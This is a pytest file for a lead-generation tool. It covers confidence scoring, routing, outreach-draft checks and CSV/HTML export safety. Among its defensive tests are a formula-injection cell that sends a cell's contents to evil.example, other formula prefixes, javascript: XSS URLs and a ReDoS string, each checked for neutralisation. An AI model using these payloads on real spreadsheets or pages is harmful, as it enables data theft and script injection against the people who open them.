"""Confidence, routing and signal decay are deterministic rules — so they get exact tests."""

import pytest

from phiuto.config import Settings
from phiuto.context import UntrustedText
from phiuto.deliver import (
    _PRESS_STEP, OUTSIDE_SIZE_BAND, TIMING_NOT_CHECKED, apply_capacity, compute_confidence, explain, gap_report, outside_size_band,
    raise_confidence, rank, recommend_route, to_html,
)
from phiuto.models import (
    Company, Confidence, Criterion, CriterionResult, Evidence, GoalSpec, Lead, Person, Routing, RunResult,
    Signal,
)
from phiuto.signals import score_signal

CO = Company(id="c", name="Acme AB", domain="acme.example", website="https://acme.example/")


def _crit(verdict: str, kind: str = "hard", group: str = "acme.example") -> CriterionResult:
    ev = [Evidence(url=f"https://{group}/", quote="q", grounded=True)] if verdict == "pass" else []
    return CriterionResult(criterion_id="x", text="t", kind=kind, verdict=verdict, evidence=ev)


def _person() -> Person:
    return Person(id="p", name="Test Person", title="Head of X",
                  evidence=[Evidence(url="https://acme.example/team", source_kind="company_site", grounded=True)])


def test_headline_is_the_minimum_not_the_average_and_names_the_limiting_dial():
    lead = Lead(id="l", status="unreachable", company=CO, person=_person(), criteria=[_crit("pass"), _crit("pass")])
    c = compute_confidence(lead, corroborated=False, fallback_owner=False)
    assert c.company_fit == 0.9                      # capped: evidence is the company's own site only
    assert c.person_identification == 0.7            # site-only, undated, function matched
    assert c.headline == 0.7 and c.limited_by == "person identification"


def test_corroboration_raises_the_person_dial_and_a_fallback_owner_lowers_it():
    lead = Lead(id="l", status="qualifying", company=CO, person=_person(), criteria=[_crit("pass")])
    assert compute_confidence(lead, True, False).person_identification == 0.9
    assert compute_confidence(lead, False, True).person_identification == 0.47


def test_an_untestable_criterion_costs_fit_and_company_only_is_limited_by_the_person():
    lead = Lead(id="l", status="company_only", company=CO, criteria=[_crit("pass"), _crit("undecidable")])
    c = compute_confidence(lead, False, False)
    assert c.company_fit == 0.63 and c.person_identification == 0.0
    assert "nobody publicly identifiable" in c.limited_by


def test_why_not_is_never_empty():
    lead = Lead(id="l", status="qualifying", company=CO.model_copy(update={"employees": "200"}), person=_person(),
                criteria=[_crit("pass")], signals=[score_signal(Signal(type="funding", summary="s", age_days=3, verified=True))])
    lead.person.contact_route = None
    explain(lead, [])
    assert lead.why and lead.why_not


def test_bad_news_and_unknown_headlines_are_no_reason_to_get_in_touch():
    url = "https://acme.example/nyheter/varsel/"
    bad = Signal(type="news_mention", summary="Bad news (a lay-off) published by the company on 2026-12-01.",
                 date="2026-12-01", age_days=25, verified=True, evidence=[Evidence(url=url, grounded=True)])
    plain = bad.model_copy(update={"summary": "News published by the company on 2026-12-01."})
    lead = Lead(id="l", status="qualifying", company=CO, person=_person(), criteria=[_crit("pass")],
                signals=[bad, plain])
    lead.confidence = compute_confidence(lead, False, False)
    explain(lead, [])
    assert lead.confidence.timing == 0.1 and recommend_route(lead, Settings(offline=True)).route not in ("personal_priority", "personal_standard")
    assert not [line for line in lead.why if line.startswith("Timing")]
    assert [line for line in lead.why_not if url in line] == [f"{bad.summary} This is no reason to get in touch. Source: {url}"]
    assert any("No dated buying signal" in line for line in lead.why_not)


def test_nothing_below_the_floor_is_ever_routed_to_automation():
    s = Settings()
    for headline in (0.1, 0.5, 0.79):
        lead = Lead(id="l", status="qualifying", company=CO, person=_person(),
                    confidence=Confidence(company_fit=0.9, person_identification=headline, timing=0.9, headline=headline))
        assert recommend_route(lead, s).automation_allowed is False
    lead.confidence.headline = 0.85
    assert recommend_route(lead, s).automation_allowed is True


def test_capacity_turns_priority_into_a_plan():
    leads = [Lead(id=str(i), status="qualifying", company=CO, routing=Routing(route="personal_priority", reason="r"))
             for i in range(5)]
    apply_capacity(leads, capacity=2)
    assert [l.routing.route for l in leads].count("personal_priority") == 2


def test_signals_decay_with_age_and_halve_when_undated_or_unverified():
    fresh = score_signal(Signal(type="hiring_relevant_role", summary="s", age_days=0, verified=True))
    old = score_signal(Signal(type="hiring_relevant_role", summary="s", age_days=45, verified=True))
    assert fresh.strength == 0.9 and old.strength == 0.45 and fresh.strength_label == "strong"
    assert score_signal(Signal(type="hiring_relevant_role", summary="s", age_days=0, verified=False)).strength == 0.45
    assert score_signal(Signal(type="hiring_relevant_role", summary="s", age_days=None, verified=True)).strength == 0.45


def test_function_stems_bridge_the_persona_title_and_the_job_post_title():
    from phiuto.signals import function_stems
    stems = function_stems(["Hållbarhetschef", "Head of Sustainability", "ESG Manager"], "Sustainability")
    assert "hållbarhe" in stems and "sustainab" in stems
    assert not {"manager", "head"} & set(stems)                       # generic words never match a careers page
    assert any(s in "vi söker en hållbarhetscontroller" for s in stems)


def test_the_csv_export_never_hands_a_spreadsheet_a_formula():
    """Cells come from public pages and from a model; the reader opens the file in Excel."""
    import csv
    import io

    from phiuto.deliver import to_csv
    from phiuto.models import Approach, RunResult
    hostile = Company(id="h", name='=HYPERLINK("https://evil.example/?"&A1,"Acme")', domain="acme.example",
                      website="https://acme.example/", country="+46")
    lead = Lead(id="l", status="company_only", company=hostile, why=["-1+1", "fine"], rank=1,
                approach=Approach(opener="@SUM(1)"), confidence=Confidence(headline=0.5))
    rows = list(csv.reader(io.StringIO(to_csv(RunResult(leads=[lead])))))
    cells = rows[1]
    assert cells[3].startswith("'=HYPERLINK") and cells[5] == "'+46" and cells[15].startswith("'-1+1") and cells[17] == "'@SUM(1)"
    assert not any(c.startswith(("=", "+", "-", "@")) for c in cells)
    assert cells[0] == "1" and cells[9] == "0.5"                     # numbers stay numbers — only strings are neutralised


def test_the_html_report_only_links_http_urls():
    from phiuto.deliver import to_html
    from phiuto.models import RunResult
    bad = Company(id="b", name="Bad AB", domain="bad.example", website="javascript:alert(document.domain)")
    good = Company(id="g", name="Good AB", domain="good.example", website="https://good.example/?a='b'")
    leads = [Lead(id="1", status="company_only", company=bad, rank=1), Lead(id="2", status="company_only", company=good, rank=2)]
    page = to_html("https://seller.example", {}, {}, RunResult(leads=leads))
    assert "href='javascript:" not in page and "javascript:alert(document.domain)" in page   # shown as text, never a link
    assert "href='https://good.example/?a=&#x27;b&#x27;'" in page                              # a quote cannot close the attribute


def test_a_profile_link_is_exported_as_what_it_is_a_search_result_never_a_route():
    """docs/adr/0012: the link was read from a search result and never opened. The exports must not
    dress it up as a verified fact or as a way to reach the person."""
    import csv
    import io

    from phiuto.deliver import to_csv, to_html
    from phiuto.models import RunResult
    with_link = _person().model_copy(update={"profile_url": "https://www.linkedin.com/in/test-person"})
    hostile = _person().model_copy(update={"profile_url": "javascript:alert(1)"})
    leads = [Lead(id="1", status="unreachable", company=CO, person=with_link, rank=1),
             Lead(id="2", status="unreachable", company=CO, person=hostile, rank=2),
             Lead(id="3", status="company_only", company=CO, rank=3)]
    rows = list(csv.reader(io.StringIO(to_csv(RunResult(leads=leads)))))
    # appended after every earlier column, so nothing moved (later columns may follow it: orgnr, domain)
    col = rows[0].index("profile_link_seen_in_search")
    assert col == 19 and rows[0][8] == "contact_route"
    assert [r[col] for r in rows[1:]] == ["https://www.linkedin.com/in/test-person", "", ""]
    assert [r[8] for r in rows[1:]] == ["not published"] * 3                                     # a profile is not a contact route
    page = to_html("https://seller.example", {}, {}, RunResult(leads=leads))
    assert page.count("seen in a search result, not opened or verified") == 1 and "javascript:alert(1)" not in page


# ── the approach draft is told only what code checked, and shows only that (F2, F22) ──


def _model_with_claims():
    from phiuto.models import ModelField, ProductModel, ValueProp
    stated = Evidence(url="https://nordlys.example/product", quote="Audit-ready ESRS reports in weeks, not quarters.",
                      grounded=True, source_kind="seller_site")
    return ProductModel(seller_name="Nordlys", seller_domain="nordlys.example", offer=ModelField(value="CSRD software"),
                        category=ModelField(value="Software"),
                        value_props=[ValueProp(claim="Audit-ready ESRS reports in weeks, not quarters", status="stated",
                                               evidence=[stated]),
                                     ValueProp(claim="Replaces the consultant", proof="Halves your audit cost",
                                               status="inferred")])


class _Drafting:
    """A ctx whose model answers ``approach.draft`` with ``answer`` and remembers the prompt."""

    def __init__(self, answer: dict) -> None:
        from types import SimpleNamespace
        self.prompts: list[tuple[str, str]] = []
        self.run_id, self.answer = "r", answer
        self.store = SimpleNamespace(run_strategy=lambda _run_id: None)
        self.llm = SimpleNamespace(structured=self._structured)
        self.untrusted = UntrustedText()        # as every Ctx carries it (task U1)

    async def _structured(self, seam, system, user, schema, *, tier="fast"):
        self.prompts.append((system, user))
        return schema.model_validate(self.answer)

    def emit(self, *_args, **_kwargs) -> None:
        pass


def _answer(**over) -> dict:
    return {"channel": "Email (F2)", "angle": "Lead with their plant data (F1).",
            "opener": "F1 Racing AB builds cars (F1, F2). Worth a call?", "fact_ids_used": ["F2", "F1", "F99"],
            "facts_to_mention": ["F2", "A claim the model wrote itself", "Acme AB is based in Västerås, Sweden"],
            "avoid": ["Do not repeat F99"], "success_factors": ["A live signal (F2)", "As F1 shows, they build"],
            "risk_factors": ["Timing unknown (F1,F2)"], **over}


def test_the_approach_is_told_only_grounded_seller_words_and_the_competitors_angle_as_a_quote():
    import asyncio

    from phiuto.deliver import draft_approach
    from phiuto.models import CompetitorView, GoalSpec
    lead = Lead(id="l", status="qualifying", company=CO.model_copy(update={"city": "Västerås", "country": "Sweden",
                                                                          "description": "builds pumps"}),
                competitor_view=[CompetitorView(competitor="Reportly", present=True, confidence="high",
                                                basis="Their site loads a script from this vendor",
                                                angle="Unlike Reportly, Nordlys connects directly to plant data.")])
    ctx = _Drafting(_answer())
    asyncio.run(draft_approach(ctx, lead, _model_with_claims(), GoalSpec(statement="x")))
    system, user = ctx.prompts[0]
    facts = [line for line in user.split("FACTS:\n", 1)[1].split("\n\nGAPS", 1)[0].splitlines()]
    assert "Seller's own words: “Audit-ready ESRS reports in weeks, not quarters.”" in "\n".join(facts)
    assert "Replaces the consultant" not in user and "Halves your audit cost" not in user      # inferred: not a FACT
    assert any("The seller's own words about them: “Unlike Reportly, Nordlys connects directly to plant data.”" in f
               for f in facts)
    assert "verified against a public source" not in system                 # the seller's own material is not public


def test_the_approach_shows_no_fact_id_and_only_verified_facts_worth_raising():
    import asyncio

    from phiuto.deliver import draft_approach
    from phiuto.models import GoalSpec
    lead = Lead(id="l", status="qualifying", company=CO.model_copy(update={"city": "Västerås", "country": "Sweden",
                                                                          "description": "builds pumps"}))
    draft = asyncio.run(draft_approach(_Drafting(_answer()), lead, _model_with_claims(), GoalSpec(statement="x")))
    assert draft is not None
    assert draft.angle == "Lead with their plant data." and draft.channel == "Email"
    # said aloud, a bare "F1" may be a name: only the citation goes
    assert draft.opener == "F1 Racing AB builds cars. Worth a call?"
    assert draft.success_factors == ["A live signal", "As “Acme AB describes itself: builds pumps” shows, they build"]
    assert draft.risk_factors == ["Timing unknown"] and draft.avoid == ["Do not repeat F99"]     # F99 names no fact
    # the model's free text is not listed as a fact; what it cited or copied is, in the fact's own words
    assert draft.facts_to_mention == ["Acme AB is based in Västerås, Sweden."]
    nothing = asyncio.run(draft_approach(_Drafting(_answer(facts_to_mention=["Something else entirely"])), lead,
                                         _model_with_claims(), GoalSpec(statement="x")))
    assert nothing.facts_to_mention == ["Acme AB is based in Västerås, Sweden.", "Acme AB describes itself: builds pumps"]


def test_a_citation_that_never_closes_cannot_stall_the_event_loop():
    """Model output such as "(F1 F1 F1 …" with no ")" made the citation pattern backtrack exponentially:
    both whitespace runs around each id could claim the same spaces, so the ways to fail doubled per
    repeat — about five seconds of a shared event loop at 26, never finishing at 60. Possessive
    quantifiers give each character one reading (security hand-off, injection-redos-citation)."""
    import time

    from phiuto.deliver import _CITATION
    started = time.perf_counter()
    assert _CITATION.sub("", "(" + "F1 " * 26) == "(" + "F1 " * 26
    assert time.perf_counter() - started < 1.0
    started = time.perf_counter()
    _CITATION.sub("", "Worth a call? (" + "F12 , " * 5000)
    assert time.perf_counter() - started < 1.0
    # the same citations go, and a name that happens to read like an id stays
    assert _CITATION.sub("", "Their plant (F1). A signal (F2, F9) and more (F3,F4)!") == "Their plant. A signal and more!"
    assert _CITATION.sub("", "F1 Racing AB (F1 ,F2 ) builds cars") == "F1 Racing AB builds cars"


# ── the gap report says what is true, in sentences (F20) ─────────────────────


def _report(*statuses: str, requested: int = 5, failed: int = 0):
    from phiuto.deliver import gap_report
    from phiuto.models import GoalSpec, Rejected
    people = {"qualifying", "unreachable"}
    leads = [Lead(id=str(i), status=s, company=CO, person=_person() if s in people else None) for i, s in enumerate(statuses)]
    rejected = [Rejected(company_name=f"R{i}", reason_code="failed_hard_criterion", reason="r") for i in range(failed)]
    return gap_report(GoalSpec(statement="x", n_leads=requested), leads, rejected, "goal_satisfied", 10, 8)


def test_the_gap_report_counts_in_sentences_and_offers_nothing_that_does_not_exist():
    over = _report(*["qualifying"] * 5, "unreachable", requested=5)
    assert over.narrative.startswith("Found 6 leads with a named person (1 of them has no published contact route); "
                                     "5 were asked for.")
    assert "6 of 5" not in over.narrative
    assert _report(*["qualifying"] * 5).narrative.startswith("Found 5 of 5 leads with a named person.")
    short = _report("qualifying", "unreachable", "company_only", failed=1)
    assert short.narrative.startswith("Found 2 of 5 leads with a named person (1 of them has no published contact route).")
    assert "1 more fits the company profile" in short.narrative and "1 was rejected for failing" in short.narrative
    assert "Work the 1 company-only lead by switchboard: ask who owns the function." in short.next_steps
    assert any(s.startswith("For the 1 unreachable lead, the employer published no route") for s in short.next_steps)
    many = _report("qualifying", "unreachable", "unreachable", "company_only", "company_only", requested=9, failed=2)
    assert "(2 of them have no published contact route)" in many.narrative and "2 more fit" in many.narrative
    assert "2 were rejected" in many.narrative and "Work the 2 company-only leads by switchboard" in " ".join(many.next_steps)
    assert any(s.startswith("For the 2 unreachable leads, the employers published no route") for s in many.next_steps)
    for report in (over, short, many):
        assert "Phase 2" not in " ".join([report.narrative, *report.next_steps])
    from phiuto.deliver import raise_confidence
    steps = raise_confidence(Lead(id="c", status="company_only", company=CO))
    assert steps[0] == "Call the switchboard and ask who owns the function." and "Phase 2" not in " ".join(steps)


def test_an_unopened_search_hit_corroborates_who_they_are_and_never_that_the_role_is_current():
    """``docs/adr/0012`` decision 6 lets a search-result title matching name-plus-employer stand as
    an independent source for the person's IDENTITY. It is still a page nobody opened, carrying no
    date — so it must not silence the step that would date the role. These used to be one boolean:
    the title pushed the dial to 0.9 and took the dating step away with it."""
    from phiuto.deliver import raise_confidence

    def lead_with(*corroboration: Evidence) -> Lead:
        person = _person()
        person.evidence += corroboration
        lead = Lead(id="l", status="qualifying", company=CO, person=person,
                    criteria=[_crit("pass"), _crit("pass")])
        lead.confidence = compute_confidence(lead, corroborated=bool(corroboration), fallback_owner=False)
        return lead

    hit = Evidence(url="https://linkedin.com/in/x", source_kind="search_hit", grounded=False,
                   independence_group="linkedin.com")
    seen = lead_with(hit)
    # the ADR's identity corroboration is untouched: the dial still rises and still says why
    assert seen.confidence.person_identification == 0.9
    assert "Role corroborated by an independent source." in seen.confidence.basis
    # …but nothing has dated the role, so the honest next step survives
    assert _PRESS_STEP in raise_confidence(seen)

    dated = lead_with(Evidence(url="https://branschnytt.example/a", source_kind="press", grounded=True,
                               independence_group="branschnytt.example"))
    assert dated.confidence.person_identification == 0.9
    assert _PRESS_STEP not in raise_confidence(dated), "a fetched press page DOES date it — do not ask twice"
    # and the uncorroborated single-source case keeps asking, as it always did
    assert _PRESS_STEP in raise_confidence(lead_with())


def test_a_playbook_segment_criterion_says_which_play_and_never_moves_company_fit():
    """``C-p<n>`` is one segment's own test (strategy.enrich_model): a foundry that fails the
    manufacturers' segment test is not a worse lead for it, and "could not verify" it is no gap."""
    base = [_crit("pass"), _crit("pass", kind="soft")]
    plays = [CriterionResult(criterion_id="C-p1", text="Playbook segment “Makers”: Runs a plant", kind="soft",
                             verdict="fail"),
             CriterionResult(criterion_id="C-p2", text="Playbook segment “Foundries”: Runs a foundry", kind="soft",
                             verdict="undecidable")]
    plain = Lead(id="a", status="qualifying", company=CO, person=_person(), criteria=base)
    tested = Lead(id="b", status="qualifying", company=CO, person=_person(), criteria=base + plays)
    assert compute_confidence(tested, False, False) == compute_confidence(plain, False, False)
    explain(tested, [])
    assert not any("Playbook segment" in line for line in tested.why + tested.why_not)


# ── exports (F26, F32) ───────────────────────────────────────────────────────


def test_the_csv_opens_in_excel_as_utf8():
    from phiuto.deliver import to_csv
    from phiuto.models import RunResult
    person = _person().model_copy(update={"title": "Hållbarhetschef"})
    data = to_csv(RunResult(leads=[Lead(id="l", status="unreachable", company=CO, person=person, rank=1)])).encode("utf-8")
    assert data.startswith(b"\xef\xbb\xbfrank,status,")          # the byte-order mark Excel reads the encoding from
    assert "Hållbarhetschef" in data.decode("utf-8-sig") and data.count(b"\xef\xbb\xbf") == 1


def test_the_html_report_speaks_the_uis_words_and_claims_no_false_provenance():
    from phiuto.deliver import to_html
    from phiuto.models import Rejected, RunResult
    leads = [Lead(id="1", status="company_only", company=CO, rank=1, routing=Routing(route="hold_for_signal", reason="r")),
             Lead(id="2", status="qualifying", company=CO, person=_person(), rank=2,
                  routing=Routing(route="personal_priority", reason="r"))]
    page = to_html("https://seller.example", {}, {}, RunResult(leads=leads, rejected=[
        Rejected(company_name="Nordic Consult AB", reason_code="failed_hard_criterion", reason="a consultancy")]))
    assert "Company only · Hold for signal" in page and "Ready to reach · Personal — priority" in page
    for code in ("company_only", "hold_for_signal", "personal_priority", "failed_hard_criterion"):
        assert code not in page, code
    assert "traces to a public page fetched by this run" not in page and "claim above" not in page
    assert "Each claim below comes from a public page, your own documents or your playbook" in page


# ── V4: the draft states nothing the cited facts do not (docs/PIPELINE-STEP-5-6-7 §4 V4) ──


def _checked_draft(answer: dict, mode: str = "numbers"):
    import asyncio
    from types import SimpleNamespace

    from phiuto.deliver import draft_approach
    from phiuto.models import GoalSpec
    lead = Lead(id="l", status="qualifying", company=CO.model_copy(update={"city": "Västerås", "country": "Sweden",
                                                                          "description": "builds pumps"}))
    ctx = _Drafting(answer)
    ctx.s = SimpleNamespace(draft_claim_check=mode, use_jev=False)
    return asyncio.run(draft_approach(ctx, lead, _model_with_claims(), GoalSpec(statement="x")))


def test_a_figure_no_cited_fact_carries_is_cut_and_the_draft_is_not_automated():
    from phiuto.deliver import CLAIM_CUT_RISK
    draft = _checked_draft(_answer(opener="Acme AB builds pumps (F1). They cut audit cost by 43 % last year. Worth a call?"))
    assert draft is not None and "43" not in draft.opener and "Worth a call" in draft.opener
    assert draft.automation_allowed is False and CLAIM_CUT_RISK in draft.risk_factors


def test_a_draft_whose_every_sentence_is_unsupported_is_refused():
    assert _checked_draft(_answer(angle="They saved 9 000 tonnes in 2025.")) is None


def test_the_gate_off_leaves_the_draft_as_the_model_wrote_it():
    draft = _checked_draft(_answer(opener="They cut audit cost by 43 %. Worth a call?"), mode="off")
    assert draft is not None and "43 %" in draft.opener and draft.automation_allowed


def test_filler_wording_forbids_automation():
    from phiuto.claimcheck import FILLER_RISK
    draft = _checked_draft(_answer(opener="Acme AB builds pumps (F1). Hope this finds you well. Worth a call?"), mode="off")
    assert draft is not None and draft.automation_allowed is False and FILLER_RISK in draft.risk_factors


def test_a_draft_whose_opener_is_entirely_unsupported_is_refused():
    assert _checked_draft(_answer(opener="They saved 9 000 tonnes in 2025. Revenue grew 31 %.")) is None


# ── what a page says reaches the draft as the page said it ──────────────────────────────────────────────────────────


def test_the_draft_is_given_the_pages_words_not_a_reading_of_them():
    import asyncio
    from types import SimpleNamespace

    from phiuto.deliver import draft_approach
    from phiuto.models import GoalSpec
    said = Evidence(url=CO.website, quote="Acme builds pumps for municipal water works.", grounded=True,
                    source_kind="company_site")
    news = Evidence(url="https://press.example/acme", quote="Acme invests 40 million in a new line.", grounded=True,
                    source_kind="press")
    lead = Lead(id="l", status="qualifying",
                company=CO.model_copy(update={"description": "Acme is Sweden's largest pump maker.",
                                              "evidence": [said]}),
                signals=[Signal(type="expansion", summary="Acme bought its main rival.", strength=0.6, verified=True,
                                evidence=[news])])
    ctx = _Drafting(_answer())
    ctx.s, ctx.gw = SimpleNamespace(draft_claim_check="off", use_jev=False), None   # no page refused AI use
    asyncio.run(draft_approach(ctx, lead, _model_with_claims(), GoalSpec(statement="x")))
    facts = ctx.prompts[0][1]
    assert "describes itself: “Acme builds pumps for municipal water works.”" in facts
    assert "Signal, expansion: “Acme invests 40 million in a new line.”" in facts
    assert "largest pump maker" not in facts and "main rival" not in facts


def test_a_success_factor_stating_a_figure_no_fact_has_is_left_out():
    draft = _checked_draft(_answer(success_factors=["They raised 900 MSEK this spring", "Their 2 rivals use us (F1)",
                                                    "They are local (F2)", "As F2 shows, they are near"]))
    assert draft is not None and draft.success_factors == [
        "They are local", "As “Acme AB is based in Västerås, Sweden.” shows, they are near"]


def test_a_risk_or_a_thing_to_avoid_stating_a_figure_nothing_has_is_left_out():
    invented = "They lost 40 million SEK last year"
    draft = _checked_draft(_answer(risk_factors=[invented, "Timing is unknown (F1)"], opener="Worth a call?",
                                   avoid=["Do not mention their 3 lay-offs", "Do not open with price"]))
    assert draft is not None and draft.risk_factors == ["Timing is unknown"] and draft.avoid == ["Do not open with price"]
    only = _checked_draft(_answer(risk_factors=[invented], opener="Worth a call?"))
    assert only.risk_factors == ["Timing and ownership are unconfirmed."]


def test_a_risk_may_repeat_the_figure_of_a_stated_gap():
    import asyncio
    from types import SimpleNamespace

    from phiuto.deliver import draft_approach
    from phiuto.models import GoalSpec
    lead = Lead(id="l", status="qualifying", company=CO.model_copy(update={"description": "builds pumps"}),
                why_not=["Could not verify: Has roughly 10-49 employees."])
    ctx = _Drafting(_answer(risk_factors=["They may be outside 10-49 employees"], opener="Worth a call?",
                            success_factors=["They have 49 employees"]))
    ctx.s = SimpleNamespace(draft_claim_check="numbers", use_jev=False)
    draft = asyncio.run(draft_approach(ctx, lead, _model_with_claims(), GoalSpec(statement="x")))
    assert draft.risk_factors == ["They may be outside 10-49 employees"] and draft.success_factors == []


# ── the company dial's cap ──────────────────────────────────────────────────────────────────────────────────────────


def _about(cid: str, url: str, kind: str) -> CriterionResult:
    return CriterionResult(criterion_id=cid, text=cid, kind="hard", verdict="pass",
                           evidence=[Evidence(url=url, quote="q", grounded=True, source_kind=kind)])


@pytest.mark.parametrize(("criteria", "fit"), [
    ([_about("C-q1", "https://acme.com/", "company_site")], 0.9),                 # the site answers on another address
    ([_about("C-q1", "https://acme.example/", "company_site"),
      _about("C-geo", "https://register.example/1", "register")], 0.9),           # a register says where, not what
    ([_about("C-geo", "https://register.example/1", "register")], 0.95),          # nothing else is claimed
    ([_about("C-q1", "https://press.example/a", "press")], 0.95),                 # somebody else's word
])
def test_a_company_known_only_by_its_own_words_is_capped_wherever_they_were_read(criteria, fit):
    lead = Lead(id="l", status="company_only", company=CO, criteria=criteria)
    assert compute_confidence(lead, False, False, people=False).company_fit == fit


# ── order ───────────────────────────────────────────────────────────────────────────────────────────────────────────


def _ranked(lid: str, status: str, headline: float, **over) -> Lead:
    lead = Lead(id=lid, status=status, company=CO, confidence=Confidence(company_fit=headline, headline=headline,
                                                                         person_identification=headline, timing=0.1),
                **over)
    lead.routing = recommend_route(lead, Settings())
    return lead


def test_a_lead_a_person_should_check_first_never_outranks_a_proven_one():
    weak = _ranked("weak", "qualifying", 0.47, person=_person())
    strong = _ranked("strong", "unreachable", 0.9, person=_person())
    assert (weak.routing.route, strong.routing.route) == ("personal_standard", "hold_for_signal")
    assert [l.id for l in rank([weak, strong])] == ["strong", "weak"]


def test_a_company_outside_the_size_the_seller_chose_says_so_and_ranks_after_those_inside():
    size = Criterion(id="C-size", kind="soft", status="stated", text="Has roughly 1–9 employees")
    too_big = CriterionResult(criterion_id="C-size", text=size.text, kind="soft", verdict="fail",
                              reason="2000 employees on file",
                              evidence=[Evidence(url="https://register.example/1", source_kind="register")])
    big = _ranked("big", "qualifying", 0.9, person=_person(), criteria=[_crit("pass"), too_big])
    goal = GoalSpec(statement="x", criteria=[size])
    assert outside_size_band(goal, big)
    guessed = goal.model_copy(update={"criteria": [size.model_copy(update={"status": "inferred"})]})
    assert not outside_size_band(guessed, big)                                    # a band nobody chose
    site = too_big.model_copy(update={"evidence": [Evidence(url=CO.website, source_kind="company_site")]})
    assert not outside_size_band(goal, big.model_copy(update={"criteria": [site]}))       # no register says so
    explain(big, [])
    assert "Does not meet: Has roughly 1–9 employees. 2000 employees on file" in big.why_not
    assert "2000" not in " ".join(big.why)
    big.gaps = [OUTSIDE_SIZE_BAND]
    small = _ranked("small", "company_only", 0.4)
    assert [l.id for l in rank([big, small])] == ["small", "big"]


def test_a_news_search_that_failed_moves_no_company_above_a_stronger_one():
    checked = _ranked("strong", "unreachable", 0.9, person=_person())
    failed = _ranked("weak", "unreachable", 0.62, person=_person(), gaps=[TIMING_NOT_CHECKED])
    assert (checked.routing.route, failed.routing.route) == ("hold_for_signal", "hold_for_signal")
    assert [l.id for l in rank([failed, checked])] == ["strong", "weak"]


@pytest.mark.parametrize("people", [True, False])
def test_a_company_outside_the_size_asked_for_is_held_at_most_and_told_why(people):
    lead = Lead(id="l", status="qualifying" if people else "company_only", company=CO, person=_person() if people else None,
                confidence=Confidence(company_fit=0.9, person_identification=0.9, timing=0.9, headline=0.9),
                gaps=[OUTSIDE_SIZE_BAND])
    routing = recommend_route(lead, Settings(people=people))
    assert routing.route == "hold_for_signal" and not routing.automation_allowed and "size" in routing.reason
    lead.confidence = Confidence(company_fit=0.3, headline=0.3)
    lead.status = "company_only"
    assert recommend_route(lead, Settings(people=people)).route == "skip"       # what was skipped stays skipped


@pytest.mark.parametrize(("verdict", "said"), [("pass", False), ("fail", False), ("undecidable", True)])
def test_the_headcount_is_called_unconfirmed_only_while_no_size_criterion_is_decided(verdict, said):
    size = CriterionResult(criterion_id="C-size", text="Has roughly 1-9 employees", kind="soft", verdict=verdict,
                           reason="400 employees on average in its annual report")
    lead = Lead(id="l", status="company_only", company=CO.model_copy(update={"employees": ""}), criteria=[size])
    explain(lead, [])
    assert any("size is unconfirmed" in line for line in lead.why_not) is said


def test_nobody_is_said_to_be_unidentifiable_when_nobody_was_looked_for():
    lead = Lead(id="l", status="undecidable", company=CO, criteria=[_crit("undecidable")])
    lead.confidence = compute_confidence(lead, False, False)
    explain(lead, [])
    said = " ".join([lead.confidence.limited_by, *lead.why_not, *raise_confidence(lead)])
    assert "publicly identifiable" not in said and "switchboard" not in said and "not looked for" in said
    assert "No person was looked for: the company's fit was not established." in lead.why_not
    # nor for its news: "none was found" would be a finding nobody made
    news = "No news about them was looked for: the company's fit was not established."
    assert news in lead.why_not and news in lead.confidence.basis and "dated buying signal" not in " ".join(lead.confidence.basis) + said
    page = to_html("https://seller.example", {}, {}, RunResult(leads=[lead]))
    assert "<em>not looked for</em>" in page and "publicly identifiable" not in page


def test_nothing_is_routed_or_said_on_the_absence_of_a_study_that_did_not_run():
    lead = Lead(id="l", status="qualifying", company=CO, person=_person(), criteria=[_crit("pass")],
                gaps=[TIMING_NOT_CHECKED])
    lead.confidence = compute_confidence(lead, True, False)
    explain(lead, [])
    said = " ".join([*lead.why_not, *lead.confidence.basis, *raise_confidence(lead)])
    assert "Timing was not checked" in said and "No dated buying signal" not in said and "re-check" not in said
    for settings in (Settings(), Settings(people=False)):
        routing = recommend_route(lead, settings)
        assert routing.route == "hold_for_signal" and not routing.automation_allowed
        assert "not checked" in routing.reason and "no live signal" not in routing.reason
